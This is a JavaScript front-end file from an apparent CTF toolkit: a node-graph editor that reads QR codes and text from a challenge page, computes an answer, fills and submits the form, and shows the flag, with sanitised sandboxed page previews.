function wpInputs(id) { return wp.graph.links.filter(l => l.to === id).map(l => wpNode(l.from)).filter(Boolean); }

// ── sauvegarde par challenge ──
function wpStoreKey() { return state.chall ? `ctftk-webprog:${state.ctf}/${state.cat}/${state.chall}` : "ctftk-webprog:_"; }
function wpCleanNode(n) {
  if (!n.rule) return { ...n };
  const { vars, _onChange, _noVarHint, ...rule } = n.rule;
  return { ...n, rule };
}
function wpSave() {
  try {
    localStorage.setItem(wpStoreKey(), JSON.stringify({
      v: 2, url: $("#wp-url").value.trim(), graph: { nodes: wp.graph.nodes.map(wpCleanNode), links: wp.graph.links },
      rounds: $("#wp-rounds").value, stop: $("#wp-stop").value,
    }));
  } catch { /* stockage plein ou interdit */ }
}
function wpLoad() {
  let c = null;
  try { c = JSON.parse(localStorage.getItem(wpStoreKey()) || "null"); } catch { c = null; }
  wp.graph = { nodes: [], links: [] };
  wp.runs = {}; wp.sel = null; wp.loaded = true;
  if (c && c.v === 2 && c.graph) wp.graph = { nodes: c.graph.nodes || [], links: c.graph.links || [] };
  else if (c && c.v === 1) wpMigrate(c);
  if (c && c.url) $("#wp-url").value = c.url;
  if (c && c.rounds) $("#wp-rounds").value = c.rounds;
  if (c && c.stop) $("#wp-stop").value = c.stop;
  wpRender();
}
// Ancien réglage (variables + réponse + champ) -> blocs reliés.
function wpMigrate(c) {
  const g = wp.graph;
  const reads = (c.vars || []).map((v, i) => {
    const n = { id: wpId(), type: "read", x: WP_COL_X[0], y: 16 + i * 170, name: v.name, kind: v.kind || "text", sel: v.sel, desc: v.desc, filter: v.filter || "", format: v.format || "", regex: v.regex || "", all: !!v.all };
    g.nodes.push(n); return n;
  });
  let src = null;
  const tree = c.rule && c.rule.blockTree;
  if (tree && tree.t === "var") src = reads.find(r => r.name === tree.name) || null;
  else if (tree) {
    const calc = { id: wpId(), type: "calc", x: WP_COL_X[1], y: 16, name: "calc", rule: { ...c.rule }, formula: c.rule.formula || "" };
    g.nodes.push(calc); reads.forEach(r => g.links.push({ from: r.id, to: calc.id })); src = calc;
  }
  if (c.target) {
    const w = { id: wpId(), type: "write", x: WP_COL_X[2], y: 16, sel: c.target.sel, desc: c.target.desc };
    g.nodes.push(w); if (src) g.links.push({ from: src.id, to: w.id });
    const s = { id: wpId(), type: "submit", x: WP_COL_X[3], y: 16, sel: c.submit ? c.submit.sel : null, desc: c.submit ? c.submit.desc : "" };
    const r = { id: wpId(), type: "result", x: WP_COL_X[3], y: 180 };
    g.nodes.push(s, r); g.links.push({ from: w.id, to: s.id }, { from: s.id, to: r.id });
  }
}

// ── sous-onglets Socket / Page web ──
$$(".prog-subtab").forEach(b => b.addEventListener("click", () => {
  $$(".prog-subtab").forEach(x => { const on = x === b; x.classList.toggle("on", on); x.setAttribute("aria-selected", on); });
  $("#prog-sock").hidden = b.dataset.pane !== "sock";
  $("#prog-web").hidden = b.dataset.pane !== "web";
  if (b.dataset.pane === "web") { if (!wp.loaded) wpLoad(); else wpRender(); }
}));

// ── aperçu : copie inerte de la page + script de désignation ──
const WP_PICKER = `(()=>{let h=null;
const desc=t=>({tag:t.tagName.toLowerCase(),nth:+(t.dataset.wpn||0),id:t.id||"",name:t.getAttribute("name")||"",type:(t.getAttribute("type")||"").toLowerCase(),value:t.getAttribute("value")||"",src:t.getAttribute("src")||"",text:(t.innerText||t.textContent||"").trim().slice(0,600)});
document.addEventListener("mouseover",e=>{if(h)h.removeAttribute("data-wp-hover");h=e.target;if(h&&h.setAttribute)h.setAttribute("data-wp-hover","")},true);
document.addEventListener("click",e=>{e.preventDefault();e.stopPropagation();if(e.target&&e.target.tagName)parent.postMessage({wpPick:desc(e.target)},"*")},true);
document.addEventListener("submit",e=>e.preventDefault(),true);
window.addEventListener("message",e=>{const m=e.data&&e.data.wpMarks;if(!m)return;
document.querySelectorAll("[data-wp-mark]").forEach(n=>n.removeAttribute("data-wp-mark"));
for(const k of m){const n=[...document.getElementsByTagName(k.tag)].find(x=>x.dataset.wpn===String(k.nth));if(n){n.setAttribute("data-wp-mark",k.label);n.style.setProperty("--wpc",k.color)}}});
})();`;
const WP_PICK_CSS = `[data-wp-hover]{outline:2px dashed #f59f00!important;outline-offset:1px;cursor:crosshair!important}
[data-wp-mark]{outline:3px solid var(--wpc,#e8590c)!important;outline-offset:2px}`;

function wpBuildDoc(html, url, images) {
  const doc = new DOMParser().parseFromString(html || "", "text/html");
  // numéros « n-ième <tag> du document » posés AVANT de retirer quoi que ce
  // soit : ils doivent correspondre à ceux du serveur (html_dom.Dom.find)
  const cnt = {};
  doc.querySelectorAll("*").forEach(n => { const t = n.tagName.toLowerCase(); cnt[t] = cnt[t] || 0; n.setAttribute("data-wpn", cnt[t]++); });
  // contenu NON fiable (site cible) : scripts, cadres, redirections et
  // gestionnaires on* retirés ; le cadre est en plus sandboxé sans same-origin
  doc.querySelectorAll("script, noscript, iframe, frame, frameset, object, embed, applet, base, meta[http-equiv]").forEach(n => n.remove());
  doc.querySelectorAll("*").forEach(n => {
    for (const a of [...n.attributes]) {
      if (/^on/i.test(a.name) || (/^(href|src|action|formaction|xlink:href)$/i.test(a.name) && /^\s*javascript:/i.test(a.value))) n.removeAttribute(a.name);
    }
  });
  // images vues par la session de l'outil (le QR affiché = celui qui sera lu)
  doc.querySelectorAll("img[src]").forEach(n => { const s = n.getAttribute("src"); if (images && images[s]) n.setAttribute("src", images[s]); });
  const base = doc.createElement("base"); base.setAttribute("href", url || "about:blank");
  doc.head.prepend(base);
  const st = doc.createElement("style"); st.textContent = WP_PICK_CSS; doc.head.appendChild(st);
  const sc = doc.createElement("script"); sc.textContent = WP_PICKER; doc.body.appendChild(sc);
  return "<!DOCTYPE html>" + doc.documentElement.outerHTML;
}
function wpShowPage() {
  const f = $("#wp-frame");
  $("#wp-frame-empty").hidden = !!wp.html;
  f.hidden = !wp.html;
  if (wp.html) {
    f.onload = () => wpMarks();
    f.srcdoc = wpBuildDoc(wp.html, wp.url, wp.images);
  }
}
function wpMarks() {
  const marks = [];
  wp.graph?.nodes.forEach(n => {
    if (n.sel && ["read", "write", "submit"].includes(n.type))
      marks.push({ tag: n.sel.tag, nth: n.sel.nth, label: n.name || WP_TYPES[n.type].label, color: WP_TYPES[n.type].color });
  });
  try { $("#wp-frame").contentWindow.postMessage({ wpMarks: marks }, "*"); } catch { /* cadre pas prêt */ }
}

// 404/405 sur /api/webprog : le serveur lancé est antérieur à cet onglet
function wpErr(e) {
  return /^40[45]\b/.test(e.message) ? "le serveur de l'outil n'est pas à jour : redémarre-le (ctf-toolkit), puis recharge cette page"
    : "échec : " + e.message;
}
async function wpLoadPage() {
  if (!wp.loaded) wpLoad();
  const btn = $("#btn-wp-load");
  const url = $("#wp-url").value.trim();
  if (!url) { $("#wp-status").textContent = "colle d'abord l'URL du challenge"; $("#wp-url").focus(); return; }
  setBtnPhase(btn, "busy");
  try {
    const d = await API.post("/api/webprog/load", { url, sid: wp.sid });
    Object.assign(wp, { sid: d.sid, url: d.url, html: d.html, images: d.images || {} });
    $("#wp-status").textContent = `HTTP ${d.status} · ${d.ms} ms · ${d.cookies.length} cookie(s) de session`;
    wpShowPage(); wpSave();
    setBtnPhase(btn, "ok");
    // valeurs à jour pour les blocs déjà posés (QR de cette page-ci)
    if (wp.graph.nodes.length) wpRun(false, true);
  } catch (e) {
    $("#wp-status").textContent = wpErr(e);
    setBtnPhase(btn, "err");
  }
}
$("#btn-wp-load").addEventListener("click", wpLoadPage);
$("#wp-url").addEventListener("keydown", (e) => { if (e.key === "Enter") { e.preventDefault(); wpLoadPage(); } });

// ── désignation dans l'aperçu ──
$$(".wp-pick").forEach(b => b.addEventListener("click", () => wpSetMode(b.dataset.mode)));
function wpSetMode(m, nodeId = null) {
  wp.pick = { mode: m, node: nodeId };
  $$(".wp-pick").forEach(x => x.classList.toggle("on", x.dataset.mode === m));
  $$(".wp-node").forEach(x => x.classList.toggle("picking", x.dataset.id === nodeId));
}
function wpSelOf(p) {
  const sel = { tag: p.tag, nth: p.nth };
  if (p.id) sel.id = p.id;
  if (p.name) sel.name = p.name;
  return sel;
}
function wpDescribe(p) {
  const what = { img: "image", input: "champ", textarea: "zone de texte", select: "liste", button: "bouton", form: "formulaire" }[p.tag] || `<${p.tag}>`;
  const who = p.name ? ` « ${p.name} »` : p.id ? ` #${p.id}` : ` n°${p.nth + 1}`;
  return what + who;
}
function wpNotice(msg, bad = true) {
  $("#wp-result").innerHTML = `<div class="wp-note${bad ? " bad" : ""}">${escapeHtml(msg)}</div>`;
}
window.addEventListener("message", (e) => {
  const f = $("#wp-frame");
  if (!f || e.source !== f.contentWindow || !e.data || typeof e.data.wpPick !== "object") return;
  const p = e.data.wpPick;
  // le cadre est hostile en théorie : on ne garde que des champs simples
  const pick = { tag: String(p.tag || "").toLowerCase().slice(0, 20), nth: Math.max(0, parseInt(p.nth, 10) || 0), id: String(p.id || "").slice(0, 200),
    name: String(p.name || "").slice(0, 200), type: String(p.type || "").slice(0, 20), value: String(p.value || "").slice(0, 500),
    src: String(p.src || ""), text: String(p.text || "").slice(0, 600) };
  if (!/^[a-z][a-z0-9-]*$/.test(pick.tag)) return;
  wpPicked(pick);
});
const wpIsField = (p) => ["input", "textarea", "select"].includes(p.tag) && !["submit", "button", "image"].includes(p.type);
const wpIsButton = (p) => p.tag === "button" || (p.tag === "input" && ["submit", "image", "button"].includes(p.type));

function wpPicked(p) {
  const target = wp.pick.node ? wpNode(wp.pick.node) : null;
  const mode = target ? ({ read: target.kind === "qr" ? "qr" : "text", write: "field", submit: "submit", link: "link" }[target.type] || wp.pick.mode) : wp.pick.mode;
  if (mode === "qr" && p.tag !== "img") { wpNotice("Pour un QR, clique sur l'image elle-même (balise <img>)."); return; }
  if (mode === "field" && !wpIsField(p)) { wpNotice("Clique sur le champ de saisie du formulaire (<input>, <textarea>)."); return; }
  if (mode === "field" && !p.name) { wpNotice("Ce champ n'a pas d'attribut name : le formulaire ne l'enverrait pas."); return; }
  if (mode === "submit" && !wpIsButton(p)) { wpNotice("Clique sur le bouton qui envoie le formulaire."); return; }
  let n = target;
  if (mode === "qr" || mode === "text") {
    if (!n) n = wpAddNode("read", { kind: mode, name: wpUniq(mode === "qr" ? "qr" : (/^-?\d+$/.test(p.text) ? "n" : "texte")) });
    Object.assign(n, { sel: wpSelOf(p), desc: wpDescribe(p) });
    if (mode === "qr") wpQrPreview(n, p.src);
    else wp.runs[n.id] = { ok: true, raw: p.tag === "input" || p.tag === "textarea" ? p.value : p.text };
    if (!target) wpSetMode("field");
  } else if (mode === "field") {
    if (!n) {
      n = wpAddNode("write");
      wpAutoWire(n);
    }
    Object.assign(n, { sel: wpSelOf(p), desc: wpDescribe(p) });
  } else if (mode === "submit") {
    n = n || wp.graph.nodes.find(x => x.type === "submit") || wpAddNode("submit");
    Object.assign(n, { sel: wpSelOf(p), desc: wpDescribe(p) + (p.value ? ` (« ${p.value} »)` : "") });
  } else if (mode === "link") {
    if (p.tag !== "a") { wpNotice("Clique sur un lien (balise <a>) dans la page."); return; }
    n = n || wpAddNode("link");
    Object.assign(n, { sel: wpSelOf(p), desc: `lien « ${(p.text || "").trim().slice(0, 40) || p.nth + 1} »` });
  }
  if (target) wpSetMode(wp.pick.mode);
  $("#wp-result").innerHTML = "";
  wp.sel = n ? n.id : wp.sel;
  wpSave(); wpRender();
}
// Un nouveau champ à remplir : reçoit la dernière donnée « libre » (calcul,
// sinon lecture) et part vers Envoyer -> Résultat (créés au besoin).
function wpAutoWire(w) {
  const g = wp.graph;
  const free = (t) => g.nodes.filter(x => x.type === t && !g.links.some(l => l.from === x.id)).pop();
  const src = free("calc") || free("read") || free("const");
  if (src) g.links.push({ from: src.id, to: w.id });
  let s = g.nodes.find(x => x.type === "submit");
  if (!s) s = wpAddNode("submit");
  g.links.push({ from: w.id, to: s.id });
  if (!g.nodes.some(x => x.type === "result")) {
    const r = wpAddNode("result");
    g.links.push({ from: s.id, to: r.id });
  }
}
async function wpQrPreview(n, src) {
  wp.runs[n.id] = { busy: true };
  wpRenderBoard();
  try {
    const d = await API.post("/api/webprog/qr", { sid: wp.sid, src });
    wp.runs[n.id] = d.ok ? { ok: true, raw: d.text, repaired: d.repaired } : { ok: false, error: d.error || "QR non décodé" };
  } catch (e) { wp.runs[n.id] = { ok: false, error: wpErr(e) }; }
  wpRenderBoard();
}

// ── blocs ──
function wpAddNode(type, extra = {}) {
  const def = WP_TYPES[type];
  const col = def.col;
  let y = 16;
  wp.graph.nodes.filter(n => WP_TYPES[n.type]?.col === col).forEach(n => {
    const el = document.querySelector(`.wp-node[data-id="${n.id}"]`);
    y = Math.max(y, n.y + (el ? el.offsetHeight : 150) + 16);
  });
  const n = { id: wpId(), type, x: WP_COL_X[col], y, ...extra };
  if (type === "read") Object.assign(n, { kind: n.kind || "text", filter: "", format: "", name: n.name || wpUniq("texte") });
  if (type === "const") Object.assign(n, { name: wpUniq("x"), value: "" });
  if (type === "link") Object.assign(n, { match: n.match || "", sel: null, desc: "" });
  if (type === "question") Object.assign(n, { filter: "" });
  if (type === "send") Object.assign(n, { encoding: "utf8", newline: true });
  if (type === "calc") Object.assign(n, { name: wpUniq("calc"), rule: { blockTree: null, blockLoose: [], answerPos: { x: 16, y: 16 }, formula: "", script: "", useBlocks: true }, formula: "" });
  wp.graph.nodes.push(n);
  return n;
}
function wpCalcRule(n) {
  const r = n.rule;
  r.vars = wpInputs(n.id).filter(x => x.name).map(x => ({ name: x.name }));
  r.mode = "formula"; r.useBlocks = true;
  r._noVarHint = "pas encore d'entrée : tire une flèche d'un bloc vers ce calcul";
  r._onChange = () => {
    const c = compileBlock(r.blockTree);
    n.formula = c.ok ? c.s : "";
    const code = document.querySelector(`.wp-node[data-id="${n.id}"] .wn-formula`);
    if (code) { code.textContent = n.formula || "à composer…"; code.classList.toggle("bad", !c.ok); }
    wpSave();
  };
  return r;
}
function wpApplyFilter(n, raw) {
  if (raw === undefined || raw === null || !n.filter) return { val: raw };
  try {
    const m = String(raw).match(new RegExp(n.filter));
    if (!m) return { err: "le filtre ne trouve rien" };
    return { val: m.length > 1 ? m[1] : m[0] };
  } catch { return { err: "filtre (regex) invalide" }; }
}
function wpValueHTML(n) {
  const st = wp.runs[n.id];
  if (!st) return `<span class="muted">${n.type === "result" ? "la réponse du site s'affichera ici" : "pas encore exécuté"}</span>`;
  if (st.busy) return `<span class="muted">lecture…</span>`;
  if (!st.ok) return `<span class="pv-miss">${escapeHtml(st.error || "erreur")}</span>`;
  if (n.type === "read") {
    const raw = st.raw ?? st.value;
    const f = wpApplyFilter(n, raw);
    const img = st.repaired ? `<img class="wp-qr-fix" src="${escapeHtml(st.repaired)}" alt="QR réparé" title="QR redessiné (repères remis)">` : "";
    return `${img}<span class="wn-val-t"><span class="wp-raw">${escapeHtml(String(raw ?? "").slice(0, 200))}</span>` +
      (n.filter ? (f.err ? ` <span class="pv-miss">→ ${escapeHtml(f.err)}</span>` : ` <span class="wp-arrow">→</span> <b class="wp-kept">${escapeHtml(String(f.val))}</b>`) : "") + `</span>`;
  }
  if (n.type === "result" || n.type === "submit") {
    const flag = st.flag ? `<div class="wp-flag">flag : <code>${escapeHtml(st.flag)}</code> ${flagWrapBtn(st.flag)}</div>` : "";
    return `${flag}<pre class="wn-resp">${escapeHtml(String(st.value ?? "").slice(0, 1500) || "(page vide)")}</pre>`;
  }
  if (n.type === "link") {
    return `<span class="wp-arrow">→ est allé sur</span> <code class="wn-out">${escapeHtml(String(st.value ?? "").slice(0, 200))}</code>`;
  }
  if (n.type === "send") {
    const flag = st.flag ? `<div class="wp-flag">flag : <code>${escapeHtml(st.flag)}</code> ${flagWrapBtn(st.flag)}</div>` : "";
    const lab = st.sentOk ? '<span class="wp-arrow">↗ envoyé au service :</span>'
      : st.sentOk === false ? '<span class="pv-miss">↗ non envoyé (pas connecté ?) :</span>'
      : '<span class="wp-arrow">réponse prête :</span>';
    return `${flag}${lab} <code class="wn-out">${escapeHtml(String(st.value ?? "").slice(0, 200))}</code>${st.sentOk ? ' <span class="wp-kept">✓</span>' : ""}`;
  }
  return `<code class="wn-out">${escapeHtml(String(st.value ?? "").slice(0, 300))}</code>`;
}
function wpNodeBody(n) {
  const pickBtn = (lab) => `<button type="button" class="btn-link wn-pick" title="puis clique dans l'aperçu de la page">${lab}</button>`;
  const nameIn = `<input class="wn-name" value="${escapeHtml(n.name || "")}" spellcheck="false" aria-label="nom de la donnée" title="nom de la donnée (utilisé dans les calculs)">`;
  if (n.type === "read") {
    const kinds = [["qr", "QR / image"], ["text", "texte"], ["attr", "attribut"], ["regex", "regex dans la page"]];
    return `<div class="wn-row">${nameIn}<select class="wn-kind" title="ce qu'on lit">${kinds.map(([k, l]) => `<option value="${k}"${n.kind === k ? " selected" : ""}>${l}</option>`).join("")}</select></div>
      ${n.kind === "regex" ? `<input class="wn-regex" value="${escapeHtml(n.regex || "")}" placeholder="regex, ex: (\\d+) \\+ (\\d+)" spellcheck="false">`
        : `<div class="wn-row"><span class="wn-where">${n.sel ? escapeHtml(n.desc || "élément") : '<span class="pv-miss">pas encore désigné</span>'}</span>${pickBtn(n.sel ? "changer" : "désigner")}</div>`}
      ${n.kind === "attr" ? `<input class="wn-attr" value="${escapeHtml(n.attr || "")}" placeholder="attribut (value, href, data-…)" spellcheck="false">` : ""}
      <input class="wn-filter" value="${escapeHtml(n.filter || "")}" placeholder="ne garder que (regex), ex: is (.+)" spellcheck="false" title="regex appliquée à la valeur lue ; le 1er groupe ( ) est gardé">
      <select class="wn-format" title="transformer la valeur">${PWN_FORMATS.map(([v, l]) => `<option value="${v}"${(n.format || "") === v ? " selected" : ""}>${escapeHtml(l)}</option>`).join("")}</select>`;
  }
  if (n.type === "link") {
    return `<div class="wn-link-hint muted">Va sur un lien, puis les blocs reliés après liront la page d'arrivée.</div>
      <input class="wn-match" value="${escapeHtml(n.match || "")}" placeholder="texte du lien à suivre (ex: « suivant »)" spellcheck="false" title="le 1er lien dont le texte OU l'URL contient ça. Vide + une flèche entrante = suit le lien dont le texte vaut la valeur reçue. Vide sans rien = 1er lien.">
      <div class="wn-row"><span class="wn-where">${n.sel ? escapeHtml(n.desc || "lien") : '<span class="muted">ou désigne un lien précis</span>'}</span>${pickBtn(n.sel ? "changer" : "désigner le lien")}${n.sel ? '<button type="button" class="btn-link wn-unsel">oublier</button>' : ""}</div>`;
  }
  if (n.type === "question") {
    const q = wpCurrentQuestion();
    return `<div class="wn-link-hint muted">Texte reçu du service socket (onglet Socket). Relie-le à « Suivre un lien » ou à « Envoyer au service ».</div>
      <div class="wn-qtext">${q ? escapeHtml(q.slice(0, 220)) : '<span class="pv-miss">rien reçu — connecte-toi au service et attends une question</span>'}</div>
      <input class="wn-qfilter" value="${escapeHtml(n.filter || "")}" placeholder="ne garder que (regex), ex: url\\s*:\\s*\\\"(.+?)\\\"" spellcheck="false" title="regex appliquée à la question ; le 1er groupe ( ) est gardé">`;
  }
  if (n.type === "send") {
    return `<div class="wn-link-hint muted">Renvoie la réponse au service en ligne de commande (socket).</div>
      <label class="wn-inline"><input type="checkbox" class="wn-nl"${n.newline !== false ? " checked" : ""}> ajouter un saut de ligne</label>`;
  }
  if (n.type === "const") return `${nameIn}<input class="wn-value" value="${escapeHtml(n.value ?? "")}" placeholder="valeur" spellcheck="false">`;
  if (n.type === "calc") {
    const ins = wpInputs(n.id).map(x => x.name).filter(Boolean);
    return `<div class="wn-row">${nameIn}</div>
      <div class="wn-ins">entrées : ${ins.length ? ins.map(x => `<b>${escapeHtml(x)}</b>`).join(", ") : '<span class="pv-miss">aucune flèche</span>'}</div>
      <code class="wn-formula${n.formula ? "" : " bad"}">${escapeHtml(n.formula || "à composer…")}</code>
      <button type="button" class="btn-link wn-edit">composer avec les blocs</button>`;
  }
  if (n.type === "write") return `<div class="wn-row"><span class="wn-where">${n.sel ? escapeHtml(n.desc || "champ") : '<span class="pv-miss">pas encore de champ</span>'}</span>${pickBtn(n.sel ? "changer" : "désigner")}</div>`;
  if (n.type === "submit") return `<div class="wn-row"><span class="wn-where">${n.sel ? "en cliquant " + escapeHtml(n.desc || "le bouton") : '<span class="muted">formulaire du champ rempli</span>'}</span>${pickBtn(n.sel ? "changer" : "bouton…")}${n.sel ? '<button type="button" class="btn-link wn-unsel">oublier</button>' : ""}</div>`;
  return "";
}
function wpNodeHTML(n) {
  const def = WP_TYPES[n.type] || { label: n.type, color: "#888" };
  return `<div class="wp-node t-${n.type}${wp.sel === n.id ? " sel" : ""}${wp.pick.node === n.id ? " picking" : ""}" data-id="${n.id}" style="left:${Math.round(n.x)}px;top:${Math.round(n.y)}px;--nc:${def.color}">
    <div class="wp-node-h" title="attrape ici pour déplacer"><span class="wp-node-t">${escapeHtml(def.label)}</span><button type="button" class="wp-node-del" title="supprimer ce bloc" aria-label="supprimer">×</button></div>
    <div class="wp-node-b">${wpNodeBody(n)}</div>
    <div class="wp-node-v">${wpValueHTML(n)}</div>
    ${def.ins ? `<span class="wp-port in" title="entrée : lâche une flèche ici"></span>` : ""}
    ${def.noOut ? "" : `<span class="wp-port out" title="tire une flèche depuis ici"></span>`}
  </div>`;
}

// ── tableau : rendu, flèches, glisser ──
function wpRender() {
  if (!wp.graph) return;
  wpRenderBoard();
  wpRenderEditor();
  wpMarks();
}
function wpRenderBoard() {
  const b = $("#wp-board");
  if (!b || !wp.graph) return;
  const g = wp.graph;
  b.innerHTML = `<svg class="wp-links" aria-hidden="true"><defs><marker id="wp-arrow" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z"></path></marker></defs></svg>` +
    g.nodes.map(wpNodeHTML).join("") +
    (g.nodes.length ? "" : `<div class="wp-board-empty muted">Pas encore d'étape. Clique sur un QR ou un texte dans l'aperçu au-dessus, ou ajoute un bloc avec les boutons « ajouter ».</div>`);
  b.querySelectorAll(".wp-node").forEach(el => wpWireNode(el, wpNode(el.dataset.id)));
  wpUnoverlap();
  wpSizeBoard();
  wpDrawLinks();
}
// Un bloc qui grandit (réponse longue...) ne doit pas recouvrir celui du
// dessous : on pousse vers le bas les blocs qui se chevauchent.
function wpUnoverlap() {
  const els = [...document.querySelectorAll("#wp-board .wp-node")].map(el => ({ el, n: wpNode(el.dataset.id) })).filter(o => o.n);
  els.sort((p, q) => p.n.y - q.n.y);
  for (let i = 0; i < els.length; i++) {
    for (let j = 0; j < i; j++) {
      const A = els[j], B = els[i];
      const overlapX = A.n.x < B.n.x + B.el.offsetWidth && B.n.x < A.n.x + A.el.offsetWidth;
      const bottom = A.n.y + A.el.offsetHeight + 12;
      if (overlapX && B.n.y < bottom && B.n.y >= A.n.y) { B.n.y = bottom; B.el.style.top = B.n.y + "px"; }
    }
  }
}
function wpSizeBoard() {
  const b = $("#wp-board");
  let h = 260, w = 0;
  b.querySelectorAll(".wp-node").forEach(el => { h = Math.max(h, el.offsetTop + el.offsetHeight + 40); w = Math.max(w, el.offsetLeft + el.offsetWidth + 24); });
  b.style.height = h + "px";
  b.style.minWidth = Math.max(1030, w) + "px";
}
function wpPortXY(id, side) {
  const el = document.querySelector(`.wp-node[data-id="${id}"]`);
  if (!el) return null;
  return { x: el.offsetLeft + (side === "out" ? el.offsetWidth : 0), y: el.offsetTop + 19 };
}
function wpCurve(a, c) {
  const dx = Math.max(40, Math.abs(c.x - a.x) / 2);
  return `M${a.x},${a.y} C${a.x + dx},${a.y} ${c.x - dx},${c.y} ${c.x},${c.y}`;
}
function wpDrawLinks() {
  const b = $("#wp-board"), svg = b.querySelector(".wp-links");
  svg.querySelectorAll("path.wp-link, path.wp-link-tmp").forEach(p => p.remove());
  b.querySelectorAll(".wp-link-del").forEach(x => x.remove());
  wp.graph.links.forEach((l, i) => {
    const a = wpPortXY(l.from, "out"), c = wpPortXY(l.to, "in");
    if (!a || !c) return;
    const p = document.createElementNS("http://www.w3.org/2000/svg", "path");
    p.setAttribute("d", wpCurve(a, c)); p.setAttribute("class", "wp-link"); p.setAttribute("marker-end", "url(#wp-arrow)");
    p.style.stroke = WP_TYPES[wpNode(l.from)?.type]?.color || "#888";
    svg.appendChild(p);
    const del = document.createElement("button");
    del.type = "button"; del.className = "wp-link-del"; del.textContent = "×"; del.title = "supprimer cette flèche";
    del.setAttribute("aria-label", "supprimer cette flèche");
    del.style.left = ((a.x + c.x) / 2 - 9) + "px"; del.style.top = ((a.y + c.y) / 2 - 9) + "px";
    del.addEventListener("click", () => { wp.graph.links.splice(i, 1); wpSave(); wpRender(); });
    b.appendChild(del);
  });
}
function wpReaches(from, to) {   // existe-t-il un chemin from -> to ?
  const seen = new Set([from]), todo = [from];
  while (todo.length) {
    const k = todo.pop();
    if (k === to) return true;
    wp.graph.links.filter(l => l.from === k).forEach(l => { if (!seen.has(l.to)) { seen.add(l.to); todo.push(l.to); } });
  }
  return false;
}
function wpLink(from, to) {
  const g = wp.graph, src = wpNode(from), dst = wpNode(to);
  if (!src || !dst || from === to) return;
  const def = WP_TYPES[dst.type];
  if (!def.ins) { wpNotice(`« ${def.label} » ne reçoit pas de donnée.`); return; }
  if (wpReaches(to, from)) { wpNotice("Cette flèche ferait une boucle."); return; }
  if (g.links.some(l => l.from === from && l.to === to)) return;
  if (def.ins === 1) g.links = g.links.filter(l => l.to !== to);
  g.links.push({ from, to });
  // calcul encore vide : il commence par la donnée reçue
  if (dst.type === "calc" && !dst.rule.blockTree && src.name) {
    dst.rule.blockTree = { t: "var", name: src.name };
    dst.formula = src.name;
  }
  if (dst.type === "calc") wp.sel = dst.id;
  wpSave(); wpRender();
}
function wpRenameRefs(old, nu) {
  const ren = (t) => { if (!t) return; if (t.t === "var" && t.name === old) t.name = nu; if (t.t === "op") { ren(t.a); ren(t.b); } if (t.t === "fn") (t.args || []).forEach(ren); };
  wp.graph.nodes.filter(n => n.type === "calc").forEach(n => {
    ren(n.rule.blockTree); (n.rule.blockLoose || []).forEach(x => ren(x.n));
    const c = compileBlock(n.rule.blockTree); n.formula = c.ok ? c.s : n.formula;
  });
}
function wpWireNode(el, n) {
  if (!n) return;
  const q = (s) => el.querySelector(s);
  el.addEventListener("pointerdown", (e) => {
    if (wp.sel !== n.id && !e.target.closest(".wp-port")) {
      wp.sel = n.id;
      $$(".wp-node").forEach(x => x.classList.toggle("sel", x.dataset.id === n.id));
      wpRenderEditor();
    }
  });
  q(".wp-node-del").addEventListener("click", () => {
    wp.graph.nodes = wp.graph.nodes.filter(x => x !== n);
    wp.graph.links = wp.graph.links.filter(l => l.from !== n.id && l.to !== n.id);
    delete wp.runs[n.id]; if (wp.sel === n.id) wp.sel = null;
    wpSave(); wpRender();
  });
  // déplacer par le titre
  q(".wp-node-h").addEventListener("pointerdown", (e) => {
    if (e.target.closest("button")) return;
    e.preventDefault();
    const sx = e.clientX, sy = e.clientY, ox = n.x, oy = n.y;
    el.setPointerCapture(e.pointerId);
    el.classList.add("dragging");
    const move = (ev) => {
      n.x = Math.max(0, ox + ev.clientX - sx); n.y = Math.max(0, oy + ev.clientY - sy);
      el.style.left = n.x + "px"; el.style.top = n.y + "px";
      wpDrawLinks();
    };
    const up = () => { el.removeEventListener("pointermove", move); el.classList.remove("dragging"); wpSizeBoard(); wpDrawLinks(); wpSave(); };
    el.addEventListener("pointermove", move);
    el.addEventListener("pointerup", up, { once: true });
    el.addEventListener("pointercancel", up, { once: true });
  });
  // tirer une flèche depuis la sortie
  q(".wp-port.out")?.addEventListener("pointerdown", (e) => {
    e.preventDefault(); e.stopPropagation();
    const b = $("#wp-board"), svg = b.querySelector(".wp-links");
    const a = wpPortXY(n.id, "out");
    const tmp = document.createElementNS("http://www.w3.org/2000/svg", "path");
    tmp.setAttribute("class", "wp-link-tmp"); tmp.setAttribute("marker-end", "url(#wp-arrow)");
    svg.appendChild(tmp);
    const port = e.currentTarget;
    port.setPointerCapture(e.pointerId);
    const at = (ev) => { const rc = b.getBoundingClientRect(); return { x: ev.clientX - rc.left, y: ev.clientY - rc.top }; };
    const move = (ev) => {
      tmp.setAttribute("d", wpCurve(a, at(ev)));
      $$(".wp-node.drop-ok").forEach(x => x.classList.remove("drop-ok"));
      document.elementFromPoint(ev.clientX, ev.clientY)?.closest(".wp-node")?.classList.add("drop-ok");
    };
    const up = (ev) => {
      port.removeEventListener("pointermove", move);
      tmp.remove();
      $$(".wp-node.drop-ok").forEach(x => x.classList.remove("drop-ok"));
      const hit = document.elementFromPoint(ev.clientX, ev.clientY)?.closest(".wp-node");
      if (hit && hit.dataset.id !== n.id) wpLink(n.id, hit.dataset.id);
    };
    port.addEventListener("pointermove", move);
    port.addEventListener("pointerup", up, { once: true });
  });
  // paramètres
  q(".wn-name")?.addEventListener("change", (e) => {
    const old = n.name, nu = wpUniq(e.target.value.trim().replace(/[^\w]/g, "_") || old || "x", n);
    if (nu === old) { e.target.value = old; return; }
    n.name = nu; wpRenameRefs(old, nu); wpSave(); wpRender();
  });
  q(".wn-kind")?.addEventListener("change", (e) => { n.kind = e.target.value; wpSave(); wpRenderBoard(); });
  q(".wn-regex")?.addEventListener("input", (e) => { n.regex = e.target.value; wpSave(); });
  q(".wn-attr")?.addEventListener("input", (e) => { n.attr = e.target.value; wpSave(); });
  q(".wn-filter")?.addEventListener("input", (e) => { n.filter = e.target.value; wpSave(); });
  q(".wn-filter")?.addEventListener("change", () => { const v = el.querySelector(".wp-node-v"); if (v) v.innerHTML = wpValueHTML(n); wpDrawLinks(); });
  q(".wn-format")?.addEventListener("change", (e) => { n.format = e.target.value; wpSave(); });
  q(".wn-value")?.addEventListener("input", (e) => { n.value = e.target.value; wpSave(); });
  q(".wn-match")?.addEventListener("input", (e) => { n.match = e.target.value; wpSave(); });
